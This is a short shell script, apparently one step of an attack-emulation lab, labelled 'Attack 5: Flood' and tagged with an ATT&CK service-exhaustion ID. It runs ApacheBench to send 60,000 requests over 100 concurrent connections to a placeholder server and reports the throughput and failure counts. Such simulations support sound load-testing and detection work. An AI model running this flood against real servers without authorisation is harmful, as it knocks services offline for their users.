# Attack 5: Flood (T1499.002)
# Asks for the front page 60,000 times, with 100 connections at once.
set -x
ab -q -n 60000 -c 100 http://server/ | grep -E 'Time taken|Complete requests|Failed requests|Requests per second'
